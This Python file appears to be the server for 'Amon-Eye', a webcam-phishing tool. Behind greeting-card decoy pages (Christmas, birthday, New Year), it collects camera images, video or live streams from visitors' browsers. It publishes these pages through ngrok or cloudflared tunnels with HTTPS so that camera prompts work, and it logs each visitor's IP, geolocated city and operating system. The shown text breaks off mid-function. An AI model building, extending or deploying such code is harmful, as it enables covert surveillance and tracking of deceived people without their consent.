# Import base64 to decode the image text sent by the browser into real bytes.
import base64
# Import getpass to read the ngrok auth-token without echoing it in the terminal.
import getpass
# Import ipaddress to detect private and local IP addresses.
import ipaddress
# Import json to parse the geolocation service answer.
import json
# Import logging to silence the default Werkzeug request logs.
import logging
# Import os to create folders and build file paths.
import os
# Import platform to detect the CPU architecture and operating system for tool downloads.
import platform
# Import queue to pass tunnel log lines from the reader thread to the main loop.
import queue
# Import re to find HTML tags and parse public tunnel URLs.
import re
# Import shutil to detect installed tools and copy downloaded files.
import shutil
# Import socket to detect the machine's LAN IP addresses for the startup links.
import socket
# Import subprocess to run openssl, tunnel clients and ngrok configuration.
import subprocess
# Import sys to detect a real terminal and write animation frames directly.
import sys
# Import tarfile to extract the ngrok executable from its official archive.
import tarfile
# Import threading to share the latest live frame and run the local server in background.
import threading
# Import time to add small delays for the terminal animations and the live stream.
import time
# Import urllib.error to catch download errors cleanly.
import urllib.error
# Import urllib.request to ask a geolocation service and download tunnel tools.
import urllib.request
# Import datetime to build unique filenames with the current date and time.
from datetime import datetime
# Import flask.cli to hide the default Flask startup banner.
import flask.cli as flask_cli
# Import Flask (the app), Response (streaming) and render_template / request (HTML pages and data).
from flask import Flask, Response, render_template, request
# Import make_server to run the local Flask app in a background thread for WAN sessions.
from werkzeug.serving import make_server

# Create the Flask application instance.
app = Flask(__name__)
# Reload templates on every request so a template change applies without restarting the server.
app.jinja_env.auto_reload = True
# Silence the default Werkzeug request logs (Amon-Eye prints its own readable lines).
logging.getLogger("werkzeug").setLevel(logging.ERROR)
# Hide Flask's default startup banner (Amon-Eye prints its own launch screen).
flask_cli.show_server_banner = lambda *args, **kwargs: None

# Active server mode: "images" (JPEG captures), "video" (WebM recording) or "live" (live stream).
MODE = "images"
# Target delay in milliseconds between two live frames sent by the browser (~10 fps).
LIVE_INTERVAL_MS = 70
# Width of the live frames in pixels (smaller than image captures for a faster stream).
LIVE_WIDTH = 480
# Height of the live frames in pixels.
LIVE_HEIGHT = 360
# JPEG quality (0 to 1) used for live frames: lower means smaller and faster.
LIVE_QUALITY = 0.55
# Human-readable labels for the three server modes.
MODE_LABELS = {
    # Image capture mode saves one JPEG per second in the capture folder.
    "images": "Image capture (1 JPEG per second -> captures/)",
    # Video recording mode saves one WebM video file in the capture folder.
    "video": "Video recording (WebM -> captures/)",
    # Live stream mode sends frames to the /live viewer page without saving them.
    "live": "Live stream (watch at /live)",
}

# Number of captures received since the server started (shown in the terminal).
CAPTURE_COUNT = 0
# Cache of IP -> location strings to avoid looking up the same IP twice.
GEO_CACHE = {}
# Latest JPEG frame received in live mode (None until the first frame arrives).
LIVE_FRAME = None
# Version counter increased each time a new live frame arrives.
LIVE_ID = 0
# Condition variable that protects LIVE_FRAME / LIVE_ID and wakes stream viewers instantly.
LIVE_COND = threading.Condition()
# Current video recording filename in video mode (None when no recording is active).
VIDEO_FILE = None
# Total number of bytes written for the current video recording.
VIDEO_SIZE = 0

# Social links shown in the About section.
YOUTUBE_URL = "https://www.youtube.com/@Imhotek7"
# WhatsApp community link for "Les Architectes".
WHATSAPP_URL = "https://chat.whatsapp.com/GPCe3d3OgPG4gzY1g155ZD"
# Discord server link for "Les Architectes".
DISCORD_URL = "https://discord.gg/xQjdqTBzGs"

# Default port for the local Flask server (can be changed from the menu).
PORT = 3333
# Bind address of the LAN Flask server: 0.0.0.0 listens on the LAN and loopback.
BIND_HOST = "0.0.0.0"
# Loopback address used by the local server during WAN sessions (reached by the tunnel).
WAN_LOCAL_HOST = "127.0.0.1"
# Local folder that stores tunnel binaries downloaded automatically on first WAN use (Git-ignored).
TOOLS_DIR = ".tools"
# Map CPU architectures to the official cloudflared Linux release suffix.
CLOUDFLARED_ARCHS = {"x86_64": "amd64", "amd64": "amd64", "aarch64": "arm64", "arm64": "arm64", "armv7l": "arm", "armv6l": "arm", "i386": "386", "i686": "386"}
# Map CPU architectures to the official ngrok Linux tarball suffix.
NGROK_ARCHS = {"x86_64": "amd64", "amd64": "amd64", "aarch64": "arm64", "arm64": "arm64", "armv7l": "arm", "armv6l": "arm", "i386": "386", "i686": "386"}
# HTTPS is on by default with a self-signed certificate (needed for camera prompts on other devices); menu [8] can turn it off.
HTTPS_ENABLED = True
# Folder that stores the self-signed certificate and its private key (Git-ignored by *.pem).
CERT_DIR = "certs"
# Path of the self-signed certificate used when HTTPS is enabled.
CERT_FILE = os.path.join(CERT_DIR, "cert.pem")
# Path of the private key paired with the self-signed certificate.
KEY_FILE = os.path.join(CERT_DIR, "key.pem")
# Default folder where captured images are stored (can be changed from the menu).
CAPTURE_DIR = "captures"
# Create the captures folder if it does not exist yet (no error if it already exists).
os.makedirs(CAPTURE_DIR, exist_ok=True)

# Path of the HTML page served by Flask on "/" (replaced when a template is chosen).
TEMPLATE_FILE = os.path.join("templates", "index.html")
# Folder that stores the built-in templates written for Amon-Eye.
PRESETS_DIR = os.path.join("templates", "presets")
# List of built-in templates: each entry is (file name without .html, display label).
PRESETS = [
    # Default showcase template (the original Hacking Environment page).
    ("default", "Default - Hacking Environment"),
    # Christmas template: Merry Christmas page with falling snow.
    ("christmas", "Merry Christmas"),
    # Birthday template: Happy Birthday page with falling confetti.
    ("birthday", "Happy Birthday"),
    # New Year template: Happy New Year page with twinkling stars.
    ("new_year", "Happy New Year"),
]

# Enable animations only when the output is a real terminal (not a pipe or a file).
ANIMATIONS = sys.stdout.isatty()
# ANSI reset code to return to the normal terminal color.
RESET = "\033[0m"
# ANSI bold code to make text brighter.
BOLD = "\033[1m"
# Red accent color (#ff4d5c) used for the banner and menu numbers.
RED = "\033[38;2;255;77;92m"
# Darker red color (#e11d2e) for subtle accents.
DARK_RED = "\033[38;2;225;29;46m"
# Teal color (#2dd4bf) used for success messages and the author credit.
TEAL = "\033[38;2;45;212;191m"
# Light text color (#f4f4f7) used for normal menu text.
TEXT = "\033[38;2;244;244;247m"
# Muted grey color (#9898a8) used for secondary information.
MUTED = "\033[38;2;152;152;168m"
# Amber color (#fbbf24) used for warnings and reminders.
AMBER = "\033[38;2;251;191;36m"
# White color used for the moving light sweep across the banner.
WHITE = "\033[38;2;255;255;255m"

# ANSI truecolor half-block logo: Eye of Horus, Amon in white and -Eye in red.
BANNER_LINES = [
    "\033[38;2;11;11;15m\033[48;2;11;11;15m▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀\033[0m",
    "\033[38;2;11;11;15m\033[48;2;11;11;15m▀▀▀\033[48;2;10;11;15m▀\033[48;2;8;10;14m▀▀\033[48;2;14;12;16m▀\033[38;2;10;11;15m\033[48;2;23;15;19m▀\033[48;2;32;17;22m▀\033[48;2;35;18;23m▀\033[48;2;32;16;22m▀\033[48;2;25;14;19m▀\033[38;2;11;11;15m\033[48;2;16;12;16m▀\033[48;2;10;11;15m▀\033[48;2;9;11;14m▀\033[48;2;11;11;15m▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀\033[0m",
    "\033[38;2;11;11;15m\033[48;2;10;11;15m▀\033[38;2;10;11;15m\033[48;2;19;13;17m▀\033[38;2;8;10;14m\033[48;2;90;32;40m▀\033[38;2;23;15;19m\033[48;2;161;52;64m▀\033[38;2;69;29;35m\033[48;2;147;49;60m▀\033[38;2;118;43;53m\033[48;2;93;34;42m▀\033[38;2;143;51;61m\033[48;2;49;22;28m▀\033[38;2;146;50;61m\033[48;2;25;15;20m▀\033[38;2;138;47;57m\033[48;2;15;12;16m▀\033[38;2;129;43;53m\033[48;2;11;11;15m▀\033[38;2;121;39;49m▀\033[38;2;114;35;45m\033[48;2;15;12;16m▀\033[38;2;104;30;40m\033[48;2;23;13;18m▀\033[38;2;84;24;33m\033[48;2;36;15;21m▀\033[38;2;53;18;25m\033[48;2;46;17;23m▀\033[38;2;16;12;16m\033[48;2;18;12;17m▀\033[38;2;11;11;15m\033[48;2;11;11;15m▀▀▀\033[48;2;16;16;20m▀\033[48;2;121;121;125m▀\033[38;2;12;12;16m\033[48;2;161;161;165m▀\033[38;2;11;11;15m\033[48;2;59;59;63m▀\033[48;2;8;8;12m▀\033[48;2;11;11;15m▀\033[48;2;10;10;14m▀▀▀\033[48;2;9;9;13m▀\033[48;2;10;10;14m▀\033[48;2;11;11;15m▀\033[48;2;9;9;13m▀\033[48;2;10;10;14m▀\033[48;2;11;11;15m▀▀\033[48;2;10;10;14m▀\033[48;2;9;9;13m▀▀\033[48;2;11;11;15m▀▀\033[48;2;10;10;14m▀▀\033[48;2;10;10;15m▀\033[48;2;9;9;13m▀\033[48;2;10;10;14m▀\033[48;2;11;11;15m▀▀▀\033[48;2;10;11;15m▀\033[48;2;31;15;20m▀\033[38;2;12;11;15m\033[48;2;149;38;51m▀\033[48;2;171;42;56m▀\033[48;2;171;43;56m▀▀\033[48;2;174;43;57m▀\033[48;2;119;32;43m▀\033[38;2;11;11;15m\033[48;2;12;11;15m▀\033[48;2;10;11;15m▀\033[48;2;11;11;15m▀▀\033[48;2;10;11;15m▀▀\033[48;2;11;11;15m▀\033[48;2;10;11;15m▀\033[48;2;9;11;14m▀\033[48;2;10;11;15m▀\033[48;2;11;11;15m▀▀▀▀▀▀\033[0m",
    "\033[38;2;9;10;14m\033[48;2;11;11;15m▀\033[38;2;88;29;37m\033[48;2;22;13;18m▀\033[38;2;142;42;53m\033[48;2;29;17;21m▀\033[38;2;52;21;28m\033[48;2;100;41;49m▀\033[38;2;21;14;19m\033[48;2;186;68;80m▀\033[38;2;44;23;28m\033[48;2;218;77;91m▀\033[38;2;76;33;40m\033[48;2;242;85;100m▀\033[38;2;96;38;46m\033[48;2;255;80;96m▀\033[38;2;102;38;47m\033[48;2;235;68;84m▀\033[38;2;92;34;42m\033[48;2;212;61;76m▀\033[38;2;66;25;32m\033[48;2;223;59;75m▀\033[38;2;35;17;22m\033[48;2;215;52;69m▀\033[38;2;13;12;16m\033[48;2;164;39;53m▀\033[38;2;6;10;14m\033[48;2;89;26;35m▀\033[38;2;7;10;14m\033[48;2;39;19;25m▀\033[38;2;9;10;14m\033[48;2;35;19;24m▀\033[38;2;11;11;15m\033[48;2;15;12;17m▀\033[48;2;11;11;15m▀\033[38;2;9;9;13m\033[48;2;8;8;12m▀\033[38;2;49;49;53m\033[48;2;113;113;116m▀\033[38;2;217;217;220m\033[48;2;204;204;208m▀\033[38;2;235;235;238m\033[48;2;141;141;144m▀\033[38;2;141;141;145m\033[48;2;203;203;206m▀\033[38;2;10;10;14m\033[48;2;32;32;36m▀\033[38;2;11;11;15m\033[48;2;9;9;13m▀\033[38;2;24;24;28m\033[48;2;130;130;133m▀\033[38;2;25;25;29m\033[48;2;173;173;177m▀\033[38;2;21;21;25m\033[48;2;152;152;155m▀\033[38;2;41;41;45m\033[48;2;215;215;218m▀\033[38;2;19;19;23m\033[48;2;150;150;153m▀\033[38;2;15;15;19m\033[48;2;125;125;128m▀\033[38;2;40;40;44m\033[48;2;209;209;212m▀\033[38;2;26;26;30m\033[48;2;181;181;184m▀\033[38;2;10;10;14m\033[48;2;37;37;41m▀\033[38;2;9;9;13m\033[48;2;43;43;47m▀\033[38;2;18;18;22m\033[48;2;167;167;171m▀\033[38;2;41;41;45m\033[48;2;198;198;201m▀\033[38;2;38;38;42m\033[48;2;199;199;202m▀\033[38;2;15;15;19m\033[48;2;149;149;152m▀\033[38;2;10;10;14m\033[48;2;28;28;32m▀\033[38;2;23;23;27m\033[48;2;121;121;125m▀\033[38;2;26;26;30m\033[48;2;176;176;179m▀\033[38;2;18;18;22m\033[48;2;144;144;147m▀\033[38;2;41;41;45m\033[48;2;209;209;212m▀\033[38;2;26;26;30m\033[48;2;186;186;189m▀\033[38;2;10;10;14m\033[48;2;46;46;50m▀\033[38;2;11;11;15m\033[48;2;9;9;13m▀\033[48;2;11;11;15m▀\033[38;2;9;11;14m\033[48;2;9;11;14m▀\033[38;2;42;17;23m\033[48;2;42;17;23m▀\033[38;2;232;55;72m\033[48;2;231;54;72m▀\033[38;2;205;49;65m\033[48;2;135;35;47m▀\033[38;2;144;37;49m\033[48;2;3;10;13m▀\033[38;2;146;38;50m\033[48;2;7;10;14m▀\033[38;2;148;38;50m\033[48;2;6;10;14m▀\033[38;2;104;29;39m\033[48;2;16;12;16m▀\033[38;2;32;15;20m\033[48;2;164;41;55m▀\033[38;2;23;13;18m\033[48;2;155;39;52m▀\033[38;2;11;11;15m\033[48;2;14;12;16m▀\033[38;2;12;11;15m\033[48;2;30;15;20m▀\033[38;2;27;14;19m\033[48;2;187;46;60m▀\033[38;2;26;14;19m\033[48;2;123;33;44m▀\033[38;2;10;11;15m\033[48;2;89;26;35m▀\033[38;2;30;15;20m\033[48;2;197;48;63m▀\033[38;2;46;18;24m\033[48;2;195;47;63m▀\033[38;2;24;14;18m\033[48;2;184;45;60m▀\033[38;2;9;11;15m\033[48;2;55;20;26m▀\033[38;2;11;11;15m\033[48;2;9;11;14m▀\033[48;2;11;11;15m▀▀▀▀\033[0m",
    "\033[38;2;9;10;14m\033[48;2;9;10;14m▀\033[38;2;40;20;25m\033[48;2;39;19;25m▀\033[38;2;184;63;76m\033[48;2;164;51;64m▀\033[38;2;234;77;92m\033[48;2;220;60;76m▀\033[38;2;139;49;60m\033[48;2;166;42;56m▀\033[38;2;74;30;37m\033[48;2;126;32;43m▀\033[38;2;208;65;79m\033[48;2;203;48;64m▀\033[38;2;255;61;80m\033[48;2;245;49;69m▀\033[38;2;168;36;51m\033[48;2;210;39;57m▀\033[38;2;54;19;26m\033[48;2;198;38;55m▀\033[38;2;137;33;45m\033[48;2;223;40;59m▀\033[38;2;237;48;67m\033[48;2;198;35;53m▀\033[38;2;245;47;67m\033[48;2;153;33;47m▀\033[38;2;186;40;56m\033[48;2;134;38;49m▀\033[38;2;105;31;41m\033[48;2;91;28;37m▀\033[38;2;87;28;36m\033[48;2;20;12;17m▀\033[38;2;23;14;18m\033[48;2;10;11;15m▀\033[38;2;10;10;14m\033[48;2;8;8;12m▀\033[38;2;19;19;23m\033[48;2;59;59;63m▀\033[38;2;183;183;186m\033[48;2;228;228;231m▀\033[38;2;148;148;151m\033[48;2;148;148;152m▀\033[38;2;52;52;55m\033[48;2;95;95;99m▀\033[38;2;218;218;221m\033[48;2;214;214;217m▀\033[38;2;85;85;89m\033[48;2;155;155;159m▀\033[38;2;6;6;10m\033[48;2;11;11;15m▀\033[38;2;149;149;153m\033[48;2;149;149;152m▀\033[38;2;230;230;233m\033[48;2;204;204;207m▀\033[38;2;90;90;93m\033[48;2;21;21;24m▀\033[38;2;145;145;149m\033[48;2;89;89;93m▀\033[38;2;241;241;244m\033[48;2;231;231;234m▀\033[38;2;124;124;128m\033[48;2;59;59;63m▀\033[38;2;103;103;106m\033[48;2;40;40;43m▀\033[38;2;236;236;239m\033[48;2;221;221;225m▀\033[38;2;98;98;101m\033[48;2;126;126;130m▀\033[38;2;152;152;156m\033[48;2;202;202;205m▀\033[38;2;210;210;213m\033[48;2;156;156;160m▀\033[38;2;60;60;64m\033[48;2;8;8;12m▀\033[38;2;83;83;87m\033[48;2;21;21;25m▀\033[38;2;228;228;231m\033[48;2;198;198;201m▀\033[38;2;113;113;117m\033[48;2;163;163;166m▀\033[38;2;137;137;141m\033[48;2;141;141;145m▀\033[38;2;235;235;238m\033[48;2;210;210;214m▀\033[38;2;101;101;105m\033[48;2;28;28;32m▀\033[38;2;94;94;97m\033[48;2;29;29;33m▀\033[38;2;234;234;237m\033[48;2;212;212;215m▀\033[38;2;115;115;119m\033[48;2;129;132;135m▀\033[38;2;8;7;12m\033[48;2;78;22;30m▀\033[38;2;12;11;15m\033[48;2;176;43;58m▀\033[38;2;10;11;15m\033[48;2;169;42;56m▀\033[38;2;42;17;23m\033[48;2;90;27;35m▀\033[38;2;228;54;71m\033[48;2;226;53;70m▀\033[38;2;209;50;66m\033[48;2;211;50;67m▀\033[38;2;156;39;52m\033[48;2;160;40;53m▀\033[38;2;157;40;53m\033[48;2;161;41;54m▀\033[48;2;162;41;54m▀\033[38;2;67;22;29m\033[48;2;69;22;30m▀\033[38;2;120;32;43m\033[48;2;46;18;24m▀\033[38;2;227;54;71m\033[48;2;226;53;70m▀\033[38;2;40;17;23m\033[48;2;99;28;38m▀\033[38;2;74;23;31m\033[48;2;136;36;47m▀\033[38;2;236;55;73m\033[48;2;201;48;64m▀\033[38;2;104;29;39m\033[48;2;80;25;33m▀\033[38;2;213;51;67m\033[48;2;242;56;75m▀\033[38;2;156;39;52m\033[48;2;202;49;64m▀\033[38;2;42;17;23m\033[48;2;168;42;55m▀\033[38;2;186;45;60m\033[48;2;212;51;67m▀\033[38;2;166;41;55m\033[48;2;200;48;64m▀\033[38;2;13;11;16m\033[48;2;25;14;19m▀\033[38;2;11;11;15m\033[48;2;10;11;15m▀\033[48;2;11;11;15m▀▀▀\033[0m",
    "\033[38;2;11;11;15m\033[48;2;11;11;15m▀\033[38;2;9;11;14m▀\033[38;2;15;12;16m▀\033[38;2;59;21;28m\033[48;2;8;10;14m▀\033[38;2;118;31;42m\033[48;2;6;10;14m▀\033[38;2;160;37;51m\033[48;2;32;15;21m▀\033[38;2;212;50;66m\033[48;2;136;36;47m▀\033[38;2;213;62;77m\033[48;2;66;28;34m▀\033[38;2;185;42;58m\033[48;2;140;48;58m▀\033[38;2;126;25;37m\033[48;2;51;20;27m▀\033[38;2;82;19;29m\033[48;2;5;10;14m▀\033[38;2;41;15;21m\033[48;2;15;12;16m▀\033[38;2;128;38;48m\033[48;2;129;32;44m▀\033[38;2;102;32;41m\033[48;2;72;20;28m▀\033[38;2;193;45;60m\033[48;2;188;35;52m▀\033[38;2;94;25;34m\033[48;2;111;24;35m▀\033[38;2;8;10;14m\033[48;2;7;10;13m▀\033[38;2;8;8;12m\033[48;2;26;26;30m▀\033[38;2;125;125;128m\033[48;2;198;198;201m▀\033[38;2;235;235;238m\033[48;2;166;166;169m▀\033[38;2;198;198;201m\033[48;2;27;27;31m▀\033[38;2;194;194;198m\033[48;2;23;23;27m▀\033[38;2;214;214;217m\033[48;2;71;71;75m▀\033[38;2;212;212;215m\033[48;2;229;229;232m▀\033[38;2;38;38;42m\033[48;2;98;98;102m▀\033[38;2;148;148;151m\033[48;2;148;148;151m▀\033[38;2;199;199;202m\033[48;2;202;202;206m▀\033[38;2;20;20;24m\033[48;2;20;20;24m▀\033[38;2;88;88;92m\033[48;2;90;90;93m▀\033[38;2;228;228;231m\033[48;2;231;231;234m▀\033[38;2;56;56;59m\033[48;2;56;56;60m▀\033[38;2;40;40;44m\033[48;2;41;41;45m▀\033[38;2;220;220;223m\033[48;2;224;224;227m▀\033[38;2;125;125;128m\033[48;2;112;112;116m▀\033[38;2;198;198;201m\033[48;2;135;135;139m▀\033[38;2;161;161;165m\033[48;2;218;218;221m▀\033[38;2;8;8;12m\033[48;2;87;87;90m▀\033[38;2;24;24;27m\033[48;2;113;113;117m▀\033[38;2;202;202;205m\033[48;2;228;228;231m▀\033[38;2;158;158;161m\033[48;2;93;93;96m▀\033[38;2;141;141;144m\033[48;2;139;139;143m▀\033[38;2;206;206;209m\033[48;2;209;209;212m▀\033[38;2;26;26;30m\033[48;2;27;27;31m▀\033[38;2;30;30;34m\033[48;2;31;31;35m▀\033[38;2;210;210;213m\033[48;2;213;213;217m▀\033[38;2;130;132;135m\033[48;2;134;134;137m▀\033[38;2;73;21;29m\033[48;2;7;8;12m▀\033[38;2;163;41;54m\033[48;2;10;11;15m▀\033[38;2;157;40;53m\033[48;2;8;10;14m▀\033[38;2;86;26;34m\033[48;2;42;17;23m▀\033[38;2;228;54;71m\033[48;2;232;55;72m▀\033[38;2;135;35;47m\033[48;2;193;47;62m▀\033[38;2;3;9;13m\033[48;2;120;32;43m▀\033[38;2;6;10;14m\033[48;2;122;33;44m▀\033[48;2;123;33;44m▀\033[38;2;7;10;14m\033[48;2;103;29;39m▀\033[38;2;13;11;15m\033[48;2;16;12;16m▀\033[38;2;167;42;55m\033[48;2;84;25;34m▀\033[38;2;180;44;59m\033[48;2;236;55;73m▀\033[38;2;197;48;63m\033[48;2;228;54;71m▀\033[38;2;130;34;46m\033[48;2;59;20;27m▀\033[38;2;59;20;27m\033[48;2;26;14;19m▀\033[38;2;242;56;75m\033[48;2;204;49;65m▀\033[38;2;146;38;50m\033[48;2;182;45;59m▀\033[38;2;70;23;30m\033[48;2;68;22;30m▀\033[38;2;77;24;32m\033[48;2;150;38;51m▀\033[38;2;66;22;29m\033[48;2;112;31;41m▀\033[38;2;16;12;16m\033[48;2;12;11;15m▀\033[38;2;11;11;15m\033[48;2;11;11;15m▀▀▀▀\033[0m",
    "\033[38;2;11;11;15m\033[48;2;11;11;15m▀▀▀▀\033[38;2;8;10;14m\033[48;2;9;11;15m▀\033[38;2;67;22;29m\033[48;2;100;28;37m▀\033[38;2;112;29;40m\033[48;2;59;19;27m▀\033[38;2;7;10;14m\033[48;2;8;11;14m▀\033[38;2;52;21;27m\033[48;2;9;10;14m▀\033[38;2;133;35;47m\033[48;2;20;12;17m▀\033[38;2;110;27;38m\033[48;2;64;19;27m▀\033[38;2;64;18;26m\033[48;2;97;22;32m▀\033[38;2;94;22;32m\033[48;2;99;20;31m▀\033[38;2;174;30;46m\033[48;2;79;17;26m▀\033[38;2;168;27;43m\033[48;2;31;13;18m▀\033[38;2;40;14;20m\033[48;2;10;11;15m▀\033[38;2;7;9;13m\033[48;2;11;11;15m▀\033[38;2;46;46;50m\033[48;2;14;14;18m▀\033[38;2;171;171;174m\033[48;2;18;18;22m▀\033[38;2;79;79;82m\033[48;2;12;12;16m▀\033[38;2;7;7;11m\033[48;2;11;11;15m▀\033[38;2;9;9;13m▀\033[38;2;21;21;25m▀\033[38;2;149;149;152m\033[48;2;15;15;19m▀\033[38;2;117;117;120m\033[48;2;17;17;21m▀\033[38;2;113;113;116m\033[48;2;15;15;19m▀\033[38;2;149;149;152m\033[48;2;16;16;20m▀\033[38;2;18;18;22m\033[48;2;11;11;15m▀\033[38;2;68;68;71m\033[48;2;13;13;17m▀\033[38;2;170;170;173m\033[48;2;17;17;21m▀\033[38;2;44;44;48m\033[48;2;12;12;16m▀\033[38;2;32;32;36m▀\033[38;2;165;165;168m\033[48;2;17;17;21m▀\033[38;2;82;82;86m\033[48;2;14;14;18m▀\033[38;2;28;28;32m\033[48;2;10;10;14m▀\033[38;2;138;138;141m\033[48;2;11;11;15m▀\033[38;2;187;187;190m\033[48;2;23;23;27m▀\033[38;2;183;183;186m\033[48;2;21;21;25m▀\033[38;2;112;112;115m\033[48;2;10;10;14m▀\033[38;2;17;17;21m▀\033[38;2;105;105;109m\033[48;2;15;15;19m▀\033[38;2;153;153;157m\033[48;2;17;17;21m▀\033[38;2;22;22;26m\033[48;2;11;11;15m▀\033[38;2;25;25;29m\033[48;2;12;12;16m▀\033[38;2;157;157;160m\033[48;2;17;17;21m▀\033[38;2;100;100;103m\033[48;2;14;14;18m▀\033[38;2;9;9;13m\033[48;2;11;11;15m▀\033[38;2;11;11;15m▀\033[38;2;9;11;15m▀\033[38;2;34;15;21m\033[48;2;12;11;15m▀\033[38;2;169;42;56m\033[48;2;17;12;17m▀\033[38;2;192;47;62m\033[48;2;18;12;17m▀▀▀\033[38;2;194;47;62m▀\033[38;2;161;40;54m\033[48;2;16;12;16m▀\033[38;2;22;13;18m\033[48;2;32;15;20m▀\033[38;2;29;15;20m\033[48;2;99;28;38m▀\033[38;2;218;52;68m\033[48;2;234;55;73m▀\033[38;2;186;45;60m\033[48;2;101;29;38m▀\033[38;2;18;12;17m\033[48;2;8;10;14m▀\033[38;2;9;11;14m\033[48;2;11;11;15m▀\033[38;2;68;22;30m\033[48;2;9;11;14m▀\033[38;2;177;44;58m\033[48;2;17;12;16m▀\033[38;2;195;47;62m\033[48;2;26;14;19m▀\033[38;2;168;42;55m\033[48;2;15;12;16m▀\033[38;2;55;20;26m\033[48;2;9;11;15m▀\033[38;2;10;11;15m\033[48;2;11;11;15m▀\033[38;2;11;11;15m▀▀▀▀\033[0m",
    "\033[38;2;11;11;15m\033[48;2;11;11;15m▀▀▀▀▀\033[38;2;29;14;19m\033[48;2;10;11;15m▀\033[38;2;15;12;16m\033[48;2;11;11;15m▀\033[38;2;11;11;15m▀▀\033[38;2;10;11;15m▀\033[38;2;8;11;14m▀▀\033[38;2;9;11;15m▀\033[38;2;8;11;14m▀\033[38;2;10;11;15m▀\033[38;2;11;11;15m▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀\033[38;2;10;10;14m▀▀\033[38;2;11;11;15m▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀\033[38;2;8;10;14m▀\033[38;2;112;31;41m\033[48;2;26;14;19m▀\033[38;2;218;52;69m\033[48;2;40;17;22m▀\033[38;2;154;39;52m\033[48;2;17;12;17m▀\033[38;2;23;13;18m\033[48;2;10;11;15m▀\033[38;2;10;11;15m\033[48;2;11;11;15m▀\033[38;2;11;11;15m▀▀▀\033[38;2;10;11;15m▀\033[38;2;11;11;15m▀▀▀▀▀▀▀\033[0m",
    "\033[38;2;11;11;15m\033[48;2;11;11;15m▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀▀\033[38;2;10;11;15m▀\033[38;2;9;11;15m▀\033[38;2;11;11;15m▀▀▀▀▀▀▀▀▀▀▀▀▀▀\033[0m",
]
# Visible width of the logo banner in terminal columns (72 half-block cells).
BANNER_WIDTH = 72
# Text of the version and author credit line.
CREDIT = "[v0.1]  Created by Imhotek7 | The Architect"
# Spaces used to center the credit line under the banner.
CREDIT_PAD = " " * max(0, (BANNER_WIDTH - len(CREDIT)) // 2)
# Muted separator line sized to match the banner width.
SEPARATOR = "  " + "-" * max(0, BANNER_WIDTH - 2)

# Detect which template is currently installed by comparing file contents.
def detect_template():
    # Check that the served index.html exists.
    if not os.path.isfile(TEMPLATE_FILE):
        # Fall back to the default label when the file is missing.
        return "Default - Hacking Environment"
    # Read the current templates/index.html content.
    with open(TEMPLATE_FILE, "r", encoding="utf-8", errors="replace") as f:
        # Store the current page content for comparison.
        current = f.read()
    # Compare the current page with every built-in preset.
    for key, label in PRESETS:
        # Build the path of the preset file inside templates/presets/.
        source = os.path.join(PRESETS_DIR, key + ".html")
        # Skip the preset if its file does not exist.
        if not os.path.isfile(source):
            # Try the next preset.
            continue
        # Read the preset file content.
        with open(source, "r", encoding="utf-8", errors="replace") as f:
            # Store the preset content for comparison.
            preset = f.read()
        # Return the label when the page matches this preset exactly.
        if current == preset:
            # Found the installed preset.
            return label
    # No preset matched, so the page is a custom imported template.
    return "Custom"

# Label of the template currently installed in templates/index.html.
ACTIVE_TEMPLATE = detect_template()

# Get the visitor's real IP address, including behind a tunnel or proxy.
def get_client_ip():
    # Read the Cloudflare header first (used by cloudflared tunnels).
    ip = request.headers.get("CF-Connecting-IP", "").strip()
    # Return it when it is present.
    if ip:
        # Cloudflare gives the visitor's public IP address directly.
        return ip
    # Read the X-Forwarded-For header (used by ngrok and other proxies).
    forwarded = request.headers.get("X-Forwarded-For", "").strip()
    # Return only the first address of the comma-separated list.
    if forwarded:
        # The first entry is the visitor's address.
        return forwarded.split(",")[0].strip()
    # Fall back to the direct connection address (works on the local network).
    return request.remote_addr or "unknown"

# Look up an approximate location (city, region, country) from an IP address.
def get_location(ip):
    # Try to parse the IP address to detect local or private addresses.
    try:
        # Parse the IP address text.
        addr = ipaddress.ip_address(ip)
        # Private, loopback and reserved addresses cannot be geolocated.
        if addr.is_private or addr.is_loopback or addr.is_reserved:
            # Return a clear label for local visitors.
            return "Local network"
    # If the IP text cannot be parsed, treat it as unknown.
    except ValueError:
        # Return Unknown for invalid IP addresses.
        return "Unknown"
    # Return the cached location when this IP was already looked up.
    if ip in GEO_CACHE:
        # Avoid asking the service again for the same IP.
        return GEO_CACHE[ip]
    # Ask the free ip-api.com service for the city, region and country.
    try:
        # Build the lookup URL with only the needed fields.
        url = "http://ip-api.com/json/" + ip + "?fields=status,city,regionName,country,countryCode"
        # Open the URL and wait at most 3 seconds for the answer.
        with urllib.request.urlopen(url, timeout=3) as response:
            # Decode and parse the JSON answer.
            data = json.loads(response.read().decode("utf-8"))
        # Build a readable location only when the lookup succeeded.
        if data.get("status") == "success":
            # Collect city, region and country, keeping only non-empty values.
            parts = [data.get("city", ""), data.get("regionName", ""), data.get("country", "")]
            # Join the non-empty parts with commas, or use Unknown.
            location = ", ".join(p for p in parts if p) or "Unknown"
        # Use Unknown when the service could not locate this IP.
        else:
            # The service answered but had no location for this address.
            location = "Unknown"
    # Catch any network error so the server never crashes because of geolocation.
    except Exception:
        # Use Unknown when the service is unreachable or too slow.
        location = "Unknown"
    # Remember the result for this IP.
    GEO_CACHE[ip] = location
    # Return the location string.
    return location

# Guess the visitor's operating system from the User-Agent header.
def get_os(user_agent):
    # Read the User-Agent text, or an empty string when it is missing.
    ua = user_agent or ""
    # Windows 10 and 11 both report "Windows NT 10.0".
    if "Windows NT 10.0" in ua:
        # Return the Windows 10/11 label.
        return "Windows 10/11"
    # Windows 8.1 reports "Windows NT 6.3".
    if "Windows NT 6.3" in ua:
        # Return the Windows 8.1 label.
        return "Windows 8.1"
    # Windows 8 reports "Windows NT 6.2".
    if "Windows NT 6.2" in ua:
